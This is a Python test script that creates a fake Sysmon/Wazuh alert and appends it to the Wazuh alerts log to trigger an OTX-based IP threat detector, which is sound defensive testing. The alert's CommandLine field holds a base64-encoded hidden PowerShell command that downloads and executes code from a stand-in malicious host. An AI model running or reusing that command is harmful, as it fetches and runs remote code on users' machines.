import json
import time
import os
from datetime import datetime
from core.ip_threat_detector import IPThreatDetector

# C2 IP addressing that we know will flag in OTX
# You should test an IP that is genuinely malicious according to OTX or just hardcode one.
TEST_MALICIOUS_IP = "185.220.101.1" # Example known bad Tor node

def generate_fake_sysmon_alert():
    """Generates a highly suspicious Sysmon (Event ID 3 + powershell) Wazuh alert"""
    
    timestamp = datetime.utcnow().strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "+0000"
    
    alert = {
        "timestamp": timestamp,
        "rule": {
            "level": 3,
            "description": "Sysmon - Network connection",
            "id": "100000",
            "firedtimes": 1,
            "mail": False,
            "groups": ["sysmon", "sysmon_event3"],
            "pci_dss": ["10.6.1"],
            "mitre": {"id": ["T1043"], "tactic": ["Command and Control"]}
        },
        "agent": {
            "id": "001",
            "name": "DESKTOP-TEST",
            "ip": "192.168.1.5"
        },
        "manager": {
            "name": "wazuh-manager"
        },
        "id": "1638290000.12345",
        "decoder": {
            "name": "json"
        },
        "data": {
            "win": {
                "system": {
                    "eventID": "3",
                    "computer": "DESKTOP-TEST"
                },
                "eventdata": {
                    "RuleName": "-",
                    "UtcTime": "2026-04-12 12:00:00.000",
                    "ProcessGuid": "{E2L-K-4993-94-000000}",
                    "ProcessId": "9182",
                    "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                    "CommandLine": "powershell.exe -windowstyle hidden -enc aWV4KGRvd25sb2Fkc3RyaW5nKCdodHRwOi8vbWFsaWNpb3VzLmNvbScpKQ==",
                    "User": "TESTDOMAIN\\Admin",
                    "Protocol": "tcp",
                    "Initiated": "true",
                    "SourceIsIpv6": "false",
                    "SourceIp": "192.168.1.5",
                    "SourceHostname": "DESKTOP-TEST",
                    "SourcePort": "49555",
                    "SourcePortName": "-",
                    "DestinationIsIpv6": "false",
                    "DestinationIp": TEST_MALICIOUS_IP,
                    "DestinationHostname": "-",
                    "DestinationPort": "4444",
                    "DestinationPortName": "-"
                }
            }
        },
        "location": "EventChannel"
    }
    
    return alert

def inject_alert(log_path="/var/ossec/logs/alerts/alerts.json"):
    """Injects the generated alert into the specified log file."""
    fake_alert = generate_fake_sysmon_alert()
    
    # Try reading Wazuh envvar if applicable
    target_log = os.environ.get("WAZUH_ALERTS_LOG", log_path)
    
    print(f"[*] Generating malicious Sysmon event...")
    print(f"[*] Attributed logic: PowerShell connecting to {TEST_MALICIOUS_IP} on port 4444")
    print(f"[*] Injecting into {target_log}")
    
    try:
        with open(target_log, 'a', encoding='utf-8') as f:
            f.write(json.dumps(fake_alert) + "\n")
        print("[+] SUCCESS! Alert injected.")
        print("[+] Check your otx_watcher.py daemon output (or tail the log).")
    except PermissionError:
        print(f"[!] PERMISSION DENIED: Need root to write to {target_log}.")
        print(f"[!] Run with: sudo python3 simulate_attack.py")

if __name__ == "__main__":
    inject_alert()
